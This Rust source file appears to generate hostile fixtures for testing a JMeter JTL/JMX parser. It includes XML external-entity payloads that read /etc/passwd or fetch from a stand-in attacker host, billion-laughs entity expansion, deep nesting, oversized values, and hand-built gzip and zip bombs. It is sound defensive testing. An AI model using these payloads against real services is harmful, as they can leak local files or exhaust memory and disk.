//! Files made to hurt a parser, one per case. Each must be refused.

use std::io::{self, Cursor, Write};

use flate2::write::GzEncoder;
use flate2::{Compress, Compression, Crc, FlushCompress};
use zip::ZipWriter;
use zip::unstable::write::FileOptionsExt;
use zip::write::SimpleFileOptions;

use crate::random::Random;
use crate::{Error, jmx, script};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Target {
    Jtl,
    Jmx,
}

/// Why a parser should turn the file down.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Refusal {
    Empty,
    NotText,
    DamagedArchive,
    ArchiveFiles,
    ArchiveKind,
    TooLarge,
    Doctype,
    TooDeep,
    ValueTooLong,
    BrokenXml,
    NotAJmx,
    NotAJtl,
}

pub struct Hostile {
    pub name: &'static str,
    pub target: Target,
    pub bytes: Vec<u8>,
    pub refusal: Refusal,
}

const DECLARATION: &str = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n";
/// One past the 10 MB that one value may have, with room to spare.
const LONG_VALUE: usize = 11_000_000;
const LEVELS: usize = 100_000;
/// A bomb unpacks to this many blocks of this size, past the 50 MB a JMX may have.
const BOMB_BLOCKS: usize = 60;
const BLOCK: usize = 1_000_000;

const CSV: &str = "timeStamp,elapsed,label,success\n\
                   1772528400000,12,GET /api/items,true\n\
                   1772528401000,15,GET /api/me,true\n";

fn hostile(
    name: &'static str,
    target: Target,
    refusal: Refusal,
    bytes: impl Into<Vec<u8>>,
) -> Hostile {
    Hostile {
        name,
        target,
        bytes: bytes.into(),
        refusal,
    }
}

/// A results file or a test plan around `content`.
fn document(target: Target, doctype: &str, content: &str) -> String {
    let root = match target {
        Target::Jtl => "testResults",
        Target::Jmx => "jmeterTestPlan",
    };
    format!("{DECLARATION}{doctype}<{root} version=\"1.2\">\n{content}\n</{root}>\n")
}

/// An element that holds `text` where each kind of file has free text.
fn holding(target: Target, text: &str) -> String {
    match target {
        Target::Jtl => sample("GET /", text),
        Target::Jmx => format!(
            "<hashTree><TestPlan testname=\"Plan\">\
             <stringProp name=\"TestPlan.comments\">{text}</stringProp>\
             </TestPlan><hashTree/></hashTree>"
        ),
    }
}

fn sample(label: &str, body: &str) -> String {
    format!(
        "<sample t=\"1\" ts=\"1772528400000\" s=\"true\" lb=\"{label}\">\
         <responseData class=\"java.lang.String\">{body}</responseData></sample>"
    )
}

/// The cases that exist for both kinds of file.
fn xml_cases(target: Target, files: &mut Vec<Hostile>) {
    let mut add = |name: [&'static str; 2], refusal, bytes: String| {
        let name = name[usize::from(target == Target::Jmx)];
        files.push(hostile(name, target, refusal, bytes));
    };
    let entities = |declared: &str, used: &str| {
        let doctype = format!("<!DOCTYPE x [\n{declared}\n]>\n");
        document(target, &doctype, &holding(target, used))
    };

    add(
        ["jtl-doctype", "jmx-doctype"],
        Refusal::Doctype,
        document(target, "<!DOCTYPE x>\n", &holding(target, "a")),
    );
    let mut laughs = String::from("<!ENTITY l0 \"ha\">");
    for level in 1..10 {
        let below = format!("&l{};", level - 1).repeat(10);
        laughs.push_str(&format!("\n<!ENTITY l{level} \"{below}\">"));
    }
    add(
        ["jtl-expanding-entities", "jmx-expanding-entities"],
        Refusal::Doctype,
        entities(&laughs, "&l9;"),
    );
    add(
        ["jtl-external-file", "jmx-external-file"],
        Refusal::Doctype,
        entities("<!ENTITY file SYSTEM \"file:///etc/passwd\">", "&file;"),
    );
    add(
        ["jtl-external-address", "jmx-external-address"],
        Refusal::Doctype,
        entities(
            "<!ENTITY far SYSTEM \"http://attacker.example.test/\">",
            "&far;",
        ),
    );
    add(
        ["jtl-parameter-entity", "jmx-parameter-entity"],
        Refusal::Doctype,
        entities(
            "<!ENTITY % far SYSTEM \"http://attacker.example.test/x.dtd\">\n%far;",
            "a",
        ),
    );

    let (open, close) = match target {
        Target::Jtl => (
            "<sample t=\"1\" ts=\"1772528400000\" s=\"true\" lb=\"a\">",
            "</sample>",
        ),
        Target::Jmx => ("<hashTree>", "</hashTree>"),
    };
    add(
        ["jtl-too-deep", "jmx-too-deep"],
        Refusal::TooDeep,
        document(
            target,
            "",
            &[open.repeat(LEVELS), close.repeat(LEVELS)].concat(),
        ),
    );

    let long = "x".repeat(LONG_VALUE);
    let attribute = match target {
        Target::Jtl => sample(&long, ""),
        Target::Jmx => format!("<hashTree><TestPlan testname=\"{long}\"/><hashTree/></hashTree>"),
    };
    add(
        ["jtl-long-attribute", "jmx-long-attribute"],
        Refusal::ValueTooLong,
        document(target, "", &attribute),
    );
    add(
        ["jtl-long-text", "jmx-long-text"],
        Refusal::ValueTooLong,
        document(target, "", &holding(target, &long)),
    );
}

fn gzip(bytes: &[u8]) -> io::Result<Vec<u8>> {
    let mut gzip = GzEncoder::new(Vec::new(), Compression::fast());
    gzip.write_all(bytes)?;
    gzip.finish()
}

fn zip(files: &[(&str, &[u8])], password: Option<&[u8]>) -> Result<Vec<u8>, Error> {
    let mut zip = ZipWriter::new(Cursor::new(Vec::new()));
    for (name, content) in files {
        let options = SimpleFileOptions::default();
        let options = match password {
            Some(password) => options.with_deprecated_encryption(password)?,
            None => options,
        };
        zip.start_file(*name, options)?;
        zip.write_all(content)?;
    }
    Ok(zip.finish()?.into_inner())
}

fn bomb_start() -> String {
    format!("{DECLARATION}<jmeterTestPlan version=\"1.2\">\n")
}

/// Gzip files may follow each other, so one packed block is enough.
fn gzip_bomb() -> io::Result<Vec<u8>> {
    let mut bytes = gzip(bomb_start().as_bytes())?;
    bytes.extend(gzip(&vec![b' '; BLOCK])?.repeat(BOMB_BLOCKS));
    Ok(bytes)
}

/// A piece of a deflate stream that can be followed by any other.
fn deflated(bytes: &[u8]) -> io::Result<Vec<u8>> {
    let mut packed = Vec::with_capacity(bytes.len() + 1024);
    Compress::new(Compression::fast(), false)
        .compress_vec(bytes, &mut packed, FlushCompress::Full)
        .map_err(io::Error::other)?;
    Ok(packed)
}

/// Put together by hand, because packing every byte takes seconds in a debug build.
fn zip_bomb() -> io::Result<Vec<u8>> {
    let name = b"script.jmx";
    let start = bomb_start();
    let block = vec![b' '; BLOCK];

    let mut data = deflated(start.as_bytes())?;
    data.extend(deflated(&block)?.repeat(BOMB_BLOCKS));
    // An empty last block ends the stream.
    data.extend([0x03, 0x00]);

    let mut crc = Crc::new();
    crc.update(start.as_bytes());
    let mut block_crc = Crc::new();
    block_crc.update(&block);
    for _ in 0..BOMB_BLOCKS {
        crc.combine(&block_crc);
    }

    let short = |value: u16| value.to_le_bytes();
    let long = |value: usize| (value as u32).to_le_bytes();
    // What both headers say: version 2.0, no flags, deflate, 1 January 1980, sizes.
    let common = [
        &short(20)[..],
        &short(0),
        &short(8),
        &short(0),
        &short(0x21),
        &crc.sum().to_le_bytes(),
        &long(data.len()),
        &long(start.len() + BOMB_BLOCKS * BLOCK),
        &short(name.len() as u16),
        &short(0),
    ]
    .concat();

    let mut zip = [b"PK\x03\x04", &common[..], name, &data].concat();
    let directory = zip.len();
    zip.extend([b"PK\x01\x02", &short(20)[..], &common].concat());
    // No comment, first disk, no attributes, and the file starts at the beginning.
    zip.extend([0; 14]);
    zip.extend(name);
    let size = zip.len() - directory;
    zip.extend(
        [
            b"PK\x05\x06",
            &[0; 4][..],
            &short(1),
            &short(1),
            &long(size),
            &long(directory),
            &short(0),
        ]
        .concat(),
    );
    Ok(zip)
}

fn noise() -> Vec<u8> {
    let mut random = Random::new(1, 0);
    let mut bytes: Vec<u8> = (0..4096).map(|_| random.up_to(255) as u8).collect();
    // A start that is no archive and no byte order mark, with the zero that text never has.
    bytes[..9].copy_from_slice(&[0x89, 0x03, 0x9c, 0x11, 0xc7, 0x05, 0xe2, 0x1d, 0x00]);
    bytes
}

fn archive_cases(files: &mut Vec<Hostile>) -> Result<(), Error> {
    let plan = jmx::write(&script::thread_groups(crate::Twist::default()))?;
    for (target, content, names) in [
        (
            Target::Jtl,
            CSV.as_bytes(),
            [
                "jtl-zip-two-files",
                "jtl-zip-no-file",
                "jtl-zip-password",
                "jtl-gzip-cut",
                "jtl-zip-cut",
                "jtl-binary",
                "jtl-empty",
            ],
        ),
        (
            Target::Jmx,
            plan.as_slice(),
            [
                "jmx-zip-two-files",
                "jmx-zip-no-file",
                "jmx-zip-password",
                "jmx-gzip-cut",
                "jmx-zip-cut",
                "jmx-binary",
                "jmx-empty",
            ],
        ),
    ] {
        let [two, none, password, gzip_cut, zip_cut, binary, empty] = names;
        let mut add = |name, refusal, bytes| files.push(hostile(name, target, refusal, bytes));
        add(
            two,
            Refusal::ArchiveFiles,
            zip(&[("first", content), ("second", content)], None)?,
        );
        add(none, Refusal::ArchiveFiles, zip(&[], None)?);
        add(
            password,
            Refusal::ArchiveKind,
            zip(&[("only", content)], Some(b"invented"))?,
        );
        let mut cut = gzip(content)?;
        cut.truncate(cut.len() / 2);
        add(gzip_cut, Refusal::DamagedArchive, cut);
        let mut cut = zip(&[("only", content)], None)?;
        cut.truncate(cut.len() / 2);
        add(zip_cut, Refusal::DamagedArchive, cut);
        add(binary, Refusal::NotText, noise());
        add(empty, Refusal::Empty, Vec::new());
    }
    files.push(hostile(
        "jmx-cut-off",
        Target::Jmx,
        Refusal::BrokenXml,
        &plan[..plan.len() / 2],
    ));
    Ok(())
}

pub fn files() -> Result<Vec<Hostile>, Error> {
    let mut files = Vec::new();
    xml_cases(Target::Jtl, &mut files);
    xml_cases(Target::Jmx, &mut files);
    archive_cases(&mut files)?;

    let long = "x".repeat(LONG_VALUE);
    files.push(hostile(
        "jtl-long-field",
        Target::Jtl,
        Refusal::ValueTooLong,
        format!("{CSV}1772528402000,9,{long},true\n"),
    ));
    files.push(hostile(
        "jmx-gzip-bomb",
        Target::Jmx,
        Refusal::TooLarge,
        gzip_bomb()?,
    ));
    files.push(hostile(
        "jmx-zip-bomb",
        Target::Jmx,
        Refusal::TooLarge,
        zip_bomb()?,
    ));

    let page = "<html>\n<head><title>Sign in</title></head>\n\
                <body><p>Your session has ended.</p></body>\n</html>\n";
    files.push(hostile(
        "jmx-html-page",
        Target::Jmx,
        Refusal::NotAJmx,
        page,
    ));
    files.push(hostile(
        "jtl-html-page",
        Target::Jtl,
        Refusal::NotAJtl,
        page,
    ));
    files.push(hostile(
        "jtl-prose",
        Target::Jtl,
        Refusal::NotAJtl,
        "These are the notes from the test.\nThe shop was slow after lunch.\n",
    ));
    Ok(files)
}
